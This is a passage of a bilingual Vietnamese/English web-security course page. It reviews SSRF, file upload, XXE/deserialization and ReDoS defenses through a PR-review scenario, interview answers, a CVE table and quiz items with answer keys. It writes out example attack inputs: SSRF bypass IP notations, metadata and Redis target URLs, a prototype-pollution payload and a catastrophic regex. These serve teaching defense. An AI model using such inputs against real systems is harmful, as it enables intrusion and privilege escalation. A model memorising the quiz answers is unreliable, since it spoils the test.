  <div class="lz-layer">
    <span class="lz-k">Tầng 4 · Gọi ra ngoài, chủ sở hữu lưu trữ &amp; trần truy vấn (6.1, 6.2, 6.4)</span>
    <span class="lz-v">Danh sách trắng đích gọi ra hoặc custom <code>lookup</code> ghim IP kèm tắt redirect, URL ký sẵn dùng khoá UUID do server sinh + <code>safePresignContentType()</code> + <code>keyBelongsToUser</code> + dọn bằng <code>HeadObject</code>/<code>DeleteObject</code>, tên miền media tách biệt không cookie kèm <code>nosniff</code>/<code>attachment</code>/<code>CSP: sandbox</code>, và ép trần phân trang phía server + <code>statement_timeout</code> của CSDL.</span>
  </div>
</div>

<h3>Chú giải nhanh các thuật ngữ trong bài kiểm tra</h3>
<p>Một số thuật ngữ backend xuất hiện dày trong đáp án và lời giải — lướt qua bảng một dòng này trước khi bấm giờ:</p>
<div class="kv-grid">
  <div class="kv"><span class="k">TOCTOU (kiểm lúc A, dùng lúc B)</span><span class="v">Time-of-Check to Time-of-Use: dữ liệu được kiểm ở thời điểm A rồi dùng ở thời điểm B, nhưng giữa hai lúc đó đã bị đổi (vd DNS Rebinding đổi từ IP công khai sang <code>127.0.0.1</code> giữa <code>dns.lookup()</code> và <code>fetch()</code> — xem lại <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a>).</span></div>
  <div class="kv"><span class="k">Polyglot (tệp hai định dạng)</span><span class="v">Một tệp duy nhất nhưng hợp lệ đồng thời dưới hai định dạng — như mang đầu magic bytes <code>GIF89a</code> kèm thân <code>&lt;script&gt;</code> — vượt qua bước kiểm magic bytes mà trình duyệt vẫn chạy mã được (xem lại <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>).</span></div>
  <div class="kv"><span class="k">SafeConstructor (SnakeYAML)</span><span class="v">Chế độ phân tích YAML trong Java chỉ dựng kiểu dữ liệu cơ bản (<code>String</code>, <code>Map</code>, <code>List</code>) và chặn khởi tạo class Java tuỳ ý từ thẻ YAML (xem lại <a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Bài 6.3</a>).</span></div>
  <div class="kv"><span class="k">ObjectInputFilter (Java)</span><span class="v">Bộ lọc danh sách trắng lớp, độ sâu và kích thước nhằm giới hạn những class nào được phép đi qua <code>ObjectInputStream</code> cũ của Java (xem lại <a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Bài 6.3</a>).</span></div>
  <div class="kv"><span class="k">NFA backtracking (quay lui NFA)</span><span class="v">Cách khớp regex (trong V8 và Java <code>Pattern</code>) thử từng nhánh rồi lùi lại thử nhánh khác khi không khớp — dễ bùng nổ CPU theo hàm mũ <code>O(2^n)</code> với lượng từ lồng nhau như <code>(a+)+$</code> (xem lại <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Bài 6.4</a>).</span></div>
  <div class="kv"><span class="k">StreamReadConstraints (Jackson)</span><span class="v">Bộ giới hạn của Jackson/Spring Boot chặn độ sâu lồng JSON tối đa cùng độ dài chuỗi/số ngay khi đọc luồng, ngăn payload lồng quá sâu hoặc quá cỡ (xem lại <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Bài 6.4</a>).</span></div>
</div>

<h3>Ở công ty: một pha review PR thực tế</h3>
<p>Hình dung một sprint thực tập OJT khi đồng đội mở pull request mang tên <em>"Thêm Link Preview, tải ảnh đại diện &amp; video R2, nhập tệp Excel/YAML và kiểm định tên đăng nhập"</em> trên cụm Express + Nginx + Cloudflare R2 + Spring Boot 3. Chạy thử luồng bình thường đều trơn tru, nhưng kỹ sư senior vẫn chặn gộp mã với đúng 4 góp ý gói gọn Chương 6:</p>
<ul>
<li><strong>Danh sách đen SSRF &amp; bẫy TOCTOU (6.1):</strong> <em>"Tuyến Link Preview của bạn mới chặn chuỗi <code>localhost</code> với <code>169.254.169.254</code>, gọi <code>dns.lookup()</code> thiếu <code>{ all: true }</code> rồi đưa nguyên URL gốc cho <code>fetch()</code> bật sẵn redirect — IP thập phân (<code>2852039166</code>), cú chuyển hướng <code>302</code> hay DNS Rebinding đều đâm thẳng vào Redis và metadata cloud! Còn bên Spring Boot, <code>InetAddress.isSiteLocalAddress()</code> bỏ lọt <code>169.254.0.0/16</code>, <code>127.0.0.0/8</code> lẫn CGNAT <code>100.64.0.0/10</code>. Hãy dùng danh sách trắng hoặc ghim IP đã duyệt vào socket kèm tắt redirect."</em></li>
<li><strong>Đường tắt upload &amp; điểm mù R2 presign (6.2):</strong> <em>"Mở <code>image/*</code> cho phép tải <code>image/svg+xml</code> chạy XSS ngay trên tên miền ứng dụng, còn <code>file-type</code> đơn lẻ vẫn lọt polyglot và bom điểm ảnh — hãy chỉ cho danh sách trắng PNG/JPEG/WebP, tái mã hoá qua Sharp và chuyển sang tên miền bucket tách biệt không cookie. Ở tuyến ký sẵn R2, TUYỆT ĐỐI không ký thẳng <code>Content-Type</code> client gửi (phải qua <code>safePresignContentType()</code>), đồng thời kiểm <code>keyBelongsToUser</code> và <code>HeadObject</code> + <code>DeleteObject</code> trong <code>/complete</code> vì R2 PUT không cưỡng chế chính sách <code>content-length-range</code> của AWS S3!"</em></li>
<li><strong>XXE ẩn, SnakeYAML &amp; Prototype Pollution (6.3):</strong> <em>"Dùng regex xoá chữ <code>file://</code> trước khi đọc XML từ tệp <code>.xlsx</code>/<code>.svg</code> tải lên vẫn hở SSRF qua HTTP và bom Billion Laughs — phải tắt DTD ngay ở parser. Bên Spring Boot 3.0.x, hãy nâng cấp hoặc dùng <code>SafeConstructor</code> của SnakeYAML và bỏ Jackson <code>enableDefaultTyping()</code>. Bên Express, hàm <code>deepMerge</code> mới chặn mỗi <code>__proto__</code> nên payload <code>{&#34;constructor&#34;:{&#34;prototype&#34;:{&#34;isAdmin&#34;:true}}}</code> vẫn làm bẩn <code>Object.prototype</code> — hãy chặn cả <code>__proto__</code>, <code>constructor</code>, <code>prototype</code> và dựng object bằng <code>Object.create(null)</code>."</em></li>
<li><strong>Đóng băng Event Loop &amp; bẫy kích thước ẩn (6.4):</strong> <em>"Bọc <code>/^([a-zA-Z0-9]+)+$/</code> trong <code>Promise.race</code> + <code>setTimeout</code> KHÔNG ngắt được quay lui đồng bộ trên Event Loop của Node (và luồng Tomcat cũng treo tương tự) — chặn độ dài chuỗi trước rồi viết lại regex tuyến tính. Đồng thời hạ <code>express.json({ limit: '50mb' })</code> toàn cục về <code>64kb</code> kèm <code>inflate: false</code> (chặn luồng chunked và bom gzip vượt mặt <code>Content-Length</code> trên Nginx), ép trần <code>?limit=</code> trong <code>1..100</code>, và nhớ <code>max-http-form-post-size</code> của Spring KHÔNG giới hạn JSON <code>@RequestBody</code>!"</em></li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p>Ba câu hỏi tổng hợp Chương 6 dưới đây xuất hiện rất đều ở phỏng vấn OJT và backend junior — hãy chốt thẳng kết luận lõi trong một câu rồi gọi tên đúng từng lớp phòng thủ:</p>
<ul>
<li><strong>"Nếu đã bật AWS IMDSv2 và gọi <code>dns.lookup()</code> kiểm IP trước khi truyền URL vào <code>fetch(url)</code> thì tính năng Link Preview đã an toàn trước SSRF chưa?"</strong> — Chưa: IMDSv2 chặn được đòn <code>GET</code> SSRF đơn giản vào metadata EC2 (<code>169.254.169.254</code>), nhưng kẻ tấn công vẫn bắc cầu vào dịch vụ VPC nội bộ, cổng quản trị <code>127.0.0.1</code> hay container Docker anh em (và dò cổng qua Blind SSRF). Trong khi đó, gọi <code>dns.lookup()</code> tách rời khỏi <code>fetch(url)</code> tạo ra khe tranh chấp DNS Rebinding TOCTOU (bản ghi TTL=0 đổi IP giữa lúc kiểm và lúc nối), bỏ sót nhiều bản ghi khi thiếu <code>{ all: true }</code> và sụp đổ nếu <code>fetch()</code> tự theo chuyển hướng <code>302</code>. Phải ghim IP đã duyệt vào socket chiều đi, tắt redirect, đặt timeout/maxBytes và khoá tường lửa egress.</li>
<li><strong>"API tải file của bọn anh đã kiểm magic bytes bằng <code>file-type</code> kèm <code>X-Content-Type-Options: nosniff</code>, còn REST API thì chỉ nhận JSON — vậy còn lỗ hổng upload và parsing nào vẫn đánh được không?"</strong> — Ở phía upload, magic bytes đơn lẻ không chặn được tệp polyglot, bom điểm ảnh/Zip Bomb, tệp SVG/HTML được chính server gắn MIME chủ động (thứ mà <code>nosniff</code> vẫn cho chạy!) hay lỗi RCE trong công cụ đọc metadata như ExifTool (<code>CVE-2021-22204</code>) — vẫn phải tái mã hoá ảnh (Sharp), chặn trần pixel/kích thước, đổi khoá UUID, kiểm chủ sở hữu + <code>HeadObject</code> ở presign và tách sang tên miền riêng không cookie. Ở phía parsing, API "chỉ nhận JSON" vẫn dính XXE nếu đọc tệp <code>.svg</code>/<code>.xlsx</code>/<code>.docx</code> tải lên, và <code>JSON.parse()</code> giữ nguyên <code>__proto__</code>, <code>constructor</code> làm khoá sở hữu gây Prototype Pollution (<code>CWE-1321</code>) khi đưa vào hàm gộp đệ quy viết ẩu.</li>
<li><strong>"Làm sao một request HTTP nhỏ xíu cỡ 5 KB lại đánh sập được API Node.js hoặc Spring Boot đứng sau Nginx, và vì sao <code>Promise.race</code> timeout cùng kiểm tra <code>Content-Length</code> không ngăn nổi?"</strong> — Có hai mũi DoS bất đối xứng kinh điển: (1) một chuỗi ReDoS cỡ ~30 byte kích hoạt quay lui NFA hàm mũ, đóng băng luồng Event Loop duy nhất của Node (khiến <code>Promise.race</code> + <code>setTimeout</code> không bao giờ chen vào chạy nổi trước khi regex đồng bộ xong) hoặc chiếm cạn pool luồng của Tomcat; và (2) bom giải nén <code>Content-Encoding: gzip</code> cỡ 5 KB hoặc thân <code>Transfer-Encoding: chunked</code> lách qua bước đọc header <code>Content-Length</code> và trần đường dây của Nginx rồi bung phồng hơn 1.000 lần trong RAM. Phải kết hợp trần độ dài trước regex + regex tuyến tính/RE2, <code>inflate: false</code> (hoặc giải nén theo luồng có đếm byte trả 413), trần độ sâu JSON bằng vòng lặp, ép trần phân trang (<code>API4:2023</code>) và timeout HTTP/CSDL chặt.</li>
</ul>

<div class="pitfall co-tieu-de">
  <p><strong>Bẫy — dừng lại ở lớp kiểm tra bề mặt "trông có vẻ an toàn" thay vì đóng chặt tận gốc cơ chế.</strong> Gần như mọi câu sai trong Chương 6 — cũng như phần lớn sự cố phía máy chủ ngoài đời — đều xuất phát từ bốn pha vá nửa vời: chặn chuỗi URL hay gọi <code>dns.lookup()</code> rời mà không ghim IP và tắt redirect <code>302</code> (6.1); tin magic bytes <code>file-type</code>, <code>nosniff</code> hay <code>Content-Type</code> client khai khi ký presign mà bỏ tái mã hoá, kiểm chủ sở hữu và tách tên miền (6.2); dùng regex chặn <code>file://</code> chống XXE, tưởng Base64 chống giả mạo, hay chỉ lọc <code>__proto__</code> mà quên <code>constructor.prototype</code> (6.3); và bọc ReDoS trong <code>Promise.race</code>, chỉ đọc <code>Content-Length</code> hay mở trần JSON <code>50mb</code> toàn cục / nhầm cấu hình form-post trên Tomcat (6.4). Hãy khoá từng lỗ hổng ngay ở tầng parser, socket, luồng dữ liệu và kho lưu trữ.</p>
</div>

<h3>Cách dùng điểm sau khi nộp bài</h3>
<p>Sai câu nào, hãy đối chiếu ngay với sự cố thực tế và mở lại đúng bài Chương 6 để chạy lại demo Node.js trước khi sang Chương 7:</p>
<table>
  <thead>
    <tr>
      <th>Sự cố / CVE thực tế</th>
      <th>Bài học rút ra</th>
      <th>Câu quiz &amp; ôn lại</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Capital One AWS EC2 SSRF (2019 → IMDSv2) &amp; Microsoft Exchange ProxyLogon (2021, <code>CVE-2021-26855</code>)</td>
      <td>Danh sách đen chuỗi, DNS không ghim IP và redirect đều bị vượt; hãy dùng danh sách trắng hoặc ghim IP + tắt redirect + IMDSv2 + khoá egress.</td>
      <td>Câu 1–2 · <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Bài 6.1</a></td>
    </tr>
    <tr>
      <td>WP File Manager (2020, <code>CVE-2020-25213</code>), GitLab + ExifTool (2021, <code>CVE-2021-22205</code> / <code>22204</code>) &amp; Zip Slip (2018, <code>CWE-22</code>)</td>
      <td>Không tin MIME/tên tệp client hay magic bytes đơn lẻ; tái mã hoá ảnh, khoá presign R2/S3 + chủ sở hữu <code>/complete</code>, kiểm đường dẫn nén và tách origin.</td>
      <td>Câu 3–4 · <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a></td>
    </tr>
    <tr>
      <td>Apache POI XXE (<code>CVE-2014-3529</code>), Struts 2 XStream (<code>CVE-2017-9805</code>), Lodash (<code>CVE-2019-10744</code>), Kibana (<code>CVE-2019-7609</code>) &amp; SnakeYAML (<code>CVE-2022-1471</code>)</td>
      <td>Tắt DTD ngay ở parser XML, dùng parser thuần dữ liệu (<code>JSON_SCHEMA</code> / <code>SafeConstructor</code>), và chặn đủ <code>__proto__</code>, <code>constructor</code>, <code>prototype</code>.</td>
      <td>Câu 5–6 · <a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Bài 6.3</a></td>
    </tr>
    <tr>
      <td>Stack Overflow ReDoS (20/07/2016), Cloudflare WAF ReDoS (02/07/2019), <code>semver</code> (<code>CVE-2022-25883</code>) &amp; <code>zbsm.zip</code> (2019)</td>
      <td>Chặn độ dài + dùng regex tuyến tính/RE2 (không dùng <code>Promise.race</code>); đếm byte luồng/gunzip (413), trần độ sâu JSON và ép trần <code>?limit=</code>.</td>
      <td>Câu 7–8 · <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Bài 6.4</a></td>
    </tr>
  </tbody>
</table>

<div class="note-ct">
  <p><strong>Hai ví dụ minh hoạ từ nhật ký lỗi nội bộ của dự án sinh viên (ghi chép kỹ thuật nội bộ, không phải sự cố công khai; chưa ghi nhận bị khai thác trên production):</strong></p>
  <ul>
    <li><strong>02/07/2026 (Proxy GIF phía backend — Câu 1, 2):</strong> Đưa lời gọi API GIF bên thứ ba đi qua tuyến proxy backend để giữ khoá API trên máy chủ — minh hoạ nguyên tắc proxy backend chỉ ghi cứng tên miền đối tác tin cậy, không bao giờ nhận URL tuỳ do người dùng nhập.</li>
    <li><strong>14/11/2026 (Tải lên R2 bằng URL ký sẵn, tái hiện trên MinIO lab — Câu 3, 4):</strong> Các tuyến presign ký nguyên <code>Content-Type</code> HTML/SVG/JS/XML do client gửi vào chung bucket media, tuyến <code>/complete</code> chỉ kiểm regex <code>^video/</code> mà không kiểm chủ sở hữu (khiến cron dọn hàng có thể xoá object của người khác), và tệp quá cỡ bị từ chối nhưng object vẫn nằm lại vĩnh viễn — đã vá bằng cách hạ kiểu tệp chủ động qua <code>safePresignContentType()</code>, kiểm <code>keyBelongsToUser</code> (403 <code>KEY_NOT_OWNED</code>) và xoá ngay object quá cỡ.</li>
  </ul>
</div>

<p><strong>Muốn đào sâu thêm hạ tầng xung quanh?</strong> Xem thêm các khoá <a href="/courses/object-storage">Object Storage (Cloudflare R2)</a>, <a href="/courses/cloud-aws">Cloud Fundamentals (AWS)</a>, <a href="/courses/ddos-protection">DDoS Protection &amp; Traffic Defense</a> và <a href="/courses/spring-boot">Spring Boot</a>.</p>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">OWASP SSRF Prevention Cheat Sheet</span><span class="lc-sub">Tài liệu chuẩn về tách bài toán danh sách trắng với URL công khai, ghim IP chống DNS Rebinding, tắt redirect và cô lập egress.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📁</span>
  <span class="lc-body"><span class="lc-title">OWASP File Upload Cheat Sheet</span><span class="lc-sub">Checklist đầy đủ về kiểm magic bytes, tái mã hoá ảnh, lưu khoá UUID ngoài webroot, Content-Disposition và chống Zip Slip.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">OWASP XXE Prevention Cheat Sheet</span><span class="lc-sub">Cấu hình chính xác để tắt DTD và thực thể ngoài trên Java DocumentBuilderFactory, Node.js, Python và các nền tảng phổ biến.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">OWASP Deserialization Cheat Sheet</span><span class="lc-sub">Hướng dẫn chọn định dạng thuần dữ liệu, SnakeYAML SafeConstructor, tránh polymorphic typing trên Jackson và dùng Java ObjectInputFilter.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Denial_of_Service_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">OWASP Denial of Service Cheat Sheet</span><span class="lc-sub">Tổng hợp phòng thủ chống ReDoS, bom giải nén, phân trang không trần, payload JSON khổng lồ và timeout chống Slowloris.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-6-5-lab">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Ôn lại Lab 6.5 — Lab chương 6 &amp; Mốc dự án 6</span><span class="lc-sub">Chạy lại bài thực hành phá và vá tổng hợp 4 trụ cột SSRF, tải file lên, phân tích nguy hiểm và tự gây DoS trước khi bước tiếp.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-7-1-env">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Tiếp theo: Chương 7, Bài 7.1 — Bí mật sống ở đâu, và không được ở đâu</span><span class="lc-sub">Chuyển từ lỗ hổng phía máy chủ sang quản lý bí mật: tệp .env, biến môi trường lúc chạy và kho quản lý bí mật (Secret Manager).</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 1200,
        "questions": [
          {
            "question": "A LabFlow Link Preview route validates user-supplied URLs by rejecting strings containing \"localhost\", \"127.0.0.1\", or \"169.254.169.254\", calls dns.lookup(hostname) once (without { all: true }) to verify the returned IP is public, and then runs fetch(rawUrl) with default settings. Which analysis is ACCURATE?|||Một tuyến Link Preview của LabFlow kiểm URL người dùng gửi bằng cách chặn chuỗi chứa \"localhost\", \"127.0.0.1\" hoặc \"169.254.169.254\", gọi dns.lookup(hostname) một lần (không có { all: true }) để kiểm IP trả về là công khai, rồi gọi fetch(rawUrl) với cấu hình mặc định. Phân tích nào dưới đây CHÍNH XÁC?",
            "options": [
              "Calling dns.lookup(hostname) before fetch(rawUrl) already stops alternate IP notations, HTTP 302 bounces, and DNS Rebinding; the only remaining fix is rejecting \"http://\" so only \"https://\" URLs on port 443 can reach fetch().|||Gọi dns.lookup(hostname) trước fetch(rawUrl) đã chặn xong IP biến thể, chuyển hướng 302 và DNS Rebinding; điều duy nhất còn thiếu là chặn \"http://\" để chỉ cho URL \"https://\" trên cổng 443 đi vào fetch().",
              "Switching to dns.lookup(hostname, { all: true }) and adding redirect: 'error' to fetch(rawUrl) closes every SSRF gap on its own, because Node.js fetch() automatically reuses the exact IP validated by your prior dns.lookup() call.|||Chỉ cần đổi sang dns.lookup(hostname, { all: true }) và thêm redirect: 'error' vào fetch(rawUrl) là kín hết SSRF, vì fetch() của Node.js tự động tái sử dụng chính xác IP vừa được lời gọi dns.lookup() trước đó kiểm duyệt.",
              "Still hobbled by SSRF (CWE-918, A01:2025): denylists miss 2130706433/[::ffff:a9fe:a9fe], fetch() follows 302 redirects, and separate dns.lookup() has DNS Rebinding TOCTOU + misses multi-record A/AAAA; resolve with { all: true }, pin the validated IP on the socket, disable redirects.|||Vẫn hở SSRF (CWE-918, A01:2025): danh sách đen lọt 2130706433/[::ffff:a9fe:a9fe], fetch() tự theo 302, còn tách dns.lookup() hở DNS Rebinding TOCTOU và thiếu A/AAAA khác; hãy dùng { all: true }, ghim IP vào socket và tắt redirect.",
              "This validator is only exploitable on AWS EC2 because string denylists already guard local loopback addresses; tightening the validator with a strict IPv4 octet regex and banning \"169.254.\" blocks every redirect and DNS Rebinding bypass.|||Bộ kiểm này chỉ bị khai thác trên AWS EC2 vì danh sách đen chuỗi đã bảo vệ xong loopback cục bộ; chỉ cần siết thêm regex 4 nhóm số IPv4 và cấm tiền tố \"169.254.\" là chặn gọn mọi đường vượt qua redirect lẫn DNS Rebinding."
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "C is right (review Lesson 6.1): this code fails on every classic SSRF bypass vector (CWE-918 — merged into A01:2025 Broken Access Control in OWASP Top 10:2025, formerly A10:2021). (1) String denylists fail against alternate IP representations such as decimal 2130706433 (127.0.0.1) or 2852039166 (169.254.169.254), shorthand 127.1, and IPv4-mapped IPv6 [::ffff:a9fe:a9fe]. (2) Default fetch() automatically follows HTTP 302 redirects — so an attacker URL (or even an open redirect on an allowlisted host) can bounce straight to http://169.254.169.254/latest/meta-data/ or http://127.0.0.1:6379. (3) Calling dns.lookup() once without { all: true } only inspects one record (missing dual-stack/multi-record A/AAAA responses where another record is private), AND passing rawUrl to fetch() triggers a SECOND DNS lookup — creating a DNS Rebinding TOCTOU race (TOCTOU = Time-of-Check to Time-of-Use: checked at step A, used at step B, and changed in between — here TTL=0 resolves to a public IP during validation, then flips to 127.0.0.1 when fetch() connects). Production defense for arbitrary public URLs requires: strict https: + port 443 + rejecting user:pass@, resolving with { all: true } and blocking every private/loopback/link-local/CGNAT/ULA/IPv4-mapped/NAT64 range, pinning the validated IP directly on the outbound socket via a custom lookup (handling opts?.all in Node 20+), disabling redirects (or re-validating every hop), and capping timeout + maxBytes. B is the most tempting trap because { all: true } and redirect: 'error' fix two real flaws, yet fetch(rawUrl) does NOT reuse your earlier dns.lookup() result — leaving DNS Rebinding wide open without IP pinning. A wrongly claims separate dns.lookup() stops DNS Rebinding. D wrongly claims string denylists protect loopback and that regex stops HTTP redirects or DNS changes.|||C đúng (xem lại Bài 6.1): đoạn mã này thủng ở mọi hướng vượt rào SSRF kinh điển (CWE-918 — đã gộp vào A01:2025 Broken Access Control trong OWASP Top 10:2025, trước là A10:2021). (1) Danh sách đen chuỗi thất bại trước các dạng IP thay thế như thập phân 2130706433 (127.0.0.1) hay 2852039166 (169.254.169.254), viết tắt 127.1 và IPv4-mapped IPv6 [::ffff:a9fe:a9fe]. (2) fetch() mặc định tự chạy theo chuyển hướng HTTP 302 — kẻ xấu chỉ cần một URL ngoài (hoặc lỗi open redirect ngay trên host nằm trong danh sách trắng) để bật sang http://169.254.169.254/latest/meta-data/ hay http://127.0.0.1:6379. (3) Gọi dns.lookup() không có { all: true } chỉ kiểm một bản ghi (bỏ sót khi tên miền trả nhiều bản ghi A/AAAA có lẫn IP nội bộ), VÀ đưa lại rawUrl cho fetch() làm phát sinh lần phân giải DNS THỨ HAI — mở ra khe tranh chấp DNS Rebinding TOCTOU (TOCTOU = kiểm lúc A, dùng lúc B, giữa hai lúc đó dữ liệu đã bị đổi — ở đây bản ghi TTL=0 trả IP công khai lúc kiểm rồi đổi sang 127.0.0.1 ngay lúc fetch() kết nối). Phòng thủ chuẩn cho URL công khai bất kỳ phải ghép: ép https: + cổng 443 + cấm user:pass@, phân giải với { all: true } và chặn mọi dải riêng tư/loopback/link-local/CGNAT/ULA/IPv4-mapped/NAT64, ghim chính IP đã duyệt vào socket chiều đi qua custom lookup (xử lý opts?.all trên Node 20+), tắt redirect (hoặc kiểm lại từng chặng), kèm timeout + maxBytes. B là bẫy hấp dẫn nhất vì { all: true } và redirect: 'error' sửa được hai lỗi thật, nhưng fetch(rawUrl) KHÔNG tái sử dụng kết quả dns.lookup() trước đó — nên thiếu ghim IP vẫn dính DNS Rebinding. A hiểu sai rằng dns.lookup() rời chặn được DNS Rebinding. D sai khi cho rằng danh sách đen chuỗi chặn được loopback và regex chặn được redirect hay DNS."
          },
          {
            "question": "During an architecture review, Dev 1 argues: \"Our student VPS runs Nginx + Express + Redis + Postgres in Docker Compose (no AWS EC2), and our webhook tester only returns { ok: true } without the target body, so SSRF is harmless — and on AWS, turning on IMDSv2 completely eliminates SSRF.\" Meanwhile, Dev 2 guards a Spring Boot 3 service by checking !addr.isSiteLocalAddress() and setting HttpClient.Redirect.NEVER before calling JDK HttpClient. Which assessment is CORRECT?|||Trong buổi review kiến trúc, Dev 1 nói: \"VPS sinh viên của nhóm chạy Nginx + Express + Redis + Postgres bằng Docker Compose (không dùng AWS EC2), còn API thử webhook chỉ trả { ok: true } chứ không trả nội dung trang đích, nên SSRF vô hại — còn lên AWS chỉ cần bật IMDSv2 là diệt sạch SSRF.\" Trong khi đó, Dev 2 bảo vệ service Spring Boot 3 bằng cách kiểm !addr.isSiteLocalAddress() và đặt HttpClient.Redirect.NEVER trước khi gọi JDK HttpClient. Đánh giá nào ĐÚNG?",
            "options": [
              "Both have gaps: Docker SSRF still reaches 127.0.0.1/redis:6379 and Blind SSRF scans ports/mutates internal services; IMDSv2 only stops simple GET to 169.254.169.254; Java isSiteLocalAddress() misses 169.254/16, 127/8, CGNAT & ULA while HttpClient re-resolves DNS.|||Cả hai đều hở: Docker vẫn hở 127.0.0.1/redis:6379 và Blind SSRF vẫn dò cổng/đổi dữ liệu nội bộ; IMDSv2 chỉ chặn GET đơn giản vào 169.254.169.254; Java isSiteLocalAddress() sót 169.254/16, 127/8, CGNAT, ULA và HttpClient tự phân giải lại DNS.",
              "Dev 1 is wrong about Docker Compose because sibling containers share a bridge network, yet Dev 1 is right that AWS IMDSv2 eliminates SSRF across EC2 VPCs, and Dev 2's isSiteLocalAddress() + Redirect.NEVER already blocks link-local 169.254/16 and DNS Rebinding.|||Dev 1 sai về Docker Compose vì các container anh em dùng chung mạng cầu nối, nhưng Dev 1 đúng ở chỗ AWS IMDSv2 diệt sạch SSRF trên EC2 VPC, còn isSiteLocalAddress() + Redirect.NEVER của Dev 2 đã chặn đủ link-local 169.254/16 lẫn DNS Rebinding.",
              "Dev 1 is right that Blind SSRF returning only { ok: true } has zero real security impact since no response bytes leak back, while Dev 2 only needs to add !addr.isLoopbackAddress() so JDK HttpClient becomes immune to internal pivoting without an egress firewall.|||Dev 1 đúng khi nói Blind SSRF chỉ trả { ok: true } thì vô hại vì không lộ byte phản hồi nào về ngoài, còn Dev 2 chỉ cần thêm !addr.isLoopbackAddress() là JDK HttpClient miễn nhiễm hoàn toàn với xâm nhập nội bộ mà không cần tường lửa egress.",
              "Docker Compose isolates sibling containers' TCP ports by default unless exposed on 0.0.0.0, and AWS IMDSv2 shuts down 169.254.169.254 entirely so no EC2 process can fetch IAM credentials over HTTP — leaving only Java's missing Redirect.NEVER as a real bug.|||Docker Compose mặc định cô lập cổng TCP giữa các container anh em trừ khi mở 0.0.0.0, còn AWS IMDSv2 tắt hẳn 169.254.169.254 để mọi tiến trình EC2 không lấy khoá IAM qua HTTP nữa — nên chỉ lỗi thiếu Redirect.NEVER bên Java mới đáng lo."
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A is right: every part of both teammates' reasoning misses a real server-side boundary taught in Lesson 6.1. (1) Even without AWS, a student VPS running Docker Compose exposes localhost admin endpoints and sibling containers on the shared bridge network (such as redis:6379 or minio:9000) to SSRF. (2) Even when the API only replies { ok: true }, Blind SSRF still lets attackers confirm callbacks via Out-of-Band DNS/HTTP, map open internal ports via response timing/error differences, or trigger unauthenticated state-changing internal actions. (3) AWS IMDSv2 (launched Nov 2019 after Capital One) requires a two-step PUT /latest/api/token handshake + X-aws-ec2-metadata-token header + IP hop limit (often 1), stopping simple GET SSRF against 169.254.169.254 — yet it does NOT stop pivoting to internal VPC services, localhost, Docker siblings, or endpoints allowing custom HTTP methods/headers. (4) In Java, InetAddress.isSiteLocalAddress() ONLY checks RFC 1918 (10/8, 172.16/12, 192.168/16) — missing loopback (127/8), link-local (169.254/16), CGNAT (100.64/10), IPv6 ULA (fc00::/7), and NAT64 (64:ff9b::/96) — AND checking InetAddress before calling JDK HttpClient still lets HttpClient resolve DNS a second time (needing an allowlist and/or egress proxy/firewall). B is the most tempting trap because IMDSv2 and isSiteLocalAddress() sound comprehensive on paper, yet neither covers all internal ranges or DNS Rebinding. C underestimates Blind SSRF and ignores link-local/CGNAT/DNS Rebinding. D is factually wrong about both Docker Compose networking and how IMDSv2 works.|||A đúng: cả hai đồng đội đều bỏ sót các ranh giới thực tế của Bài 6.1. (1) Dù không dùng AWS, VPS sinh viên chạy Docker Compose vẫn phơi các cổng quản trị trên 127.0.0.1 và container anh em trong chung mạng cầu nối (như redis:6379 hay minio:9000) cho SSRF. (2) Dù API chỉ trả { ok: true }, Blind SSRF vẫn cho kẻ xấu xác nhận kết nối qua kênh ngoài băng Out-of-Band (DNS/HTTP), dò cổng mở nội bộ bằng độ trễ/khác biệt lỗi, hoặc kích hoạt thao tác đổi dữ liệu trên endpoint nội bộ không xác thực. (3) AWS IMDSv2 (ra mắt tháng 11/2019 sau sự cố Capital One) yêu cầu bắt tay 2 bước PUT /latest/api/token + header X-aws-ec2-metadata-token + giới hạn bước nhảy IP (thường là 1), chặn được GET SSRF đơn giản nhắm vào 169.254.169.254 — nhưng KHÔNG chặn SSRF đánh sang dịch vụ VPC nội bộ, localhost, container Docker hay lỗ cho tuỳ chỉnh method/header. (4) Bên Java, InetAddress.isSiteLocalAddress() CHỈ phủ dải IPv4 RFC 1918 (10/8, 172.16/12, 192.168/16) — bỏ sót loopback (127/8), link-local (169.254/16), CGNAT 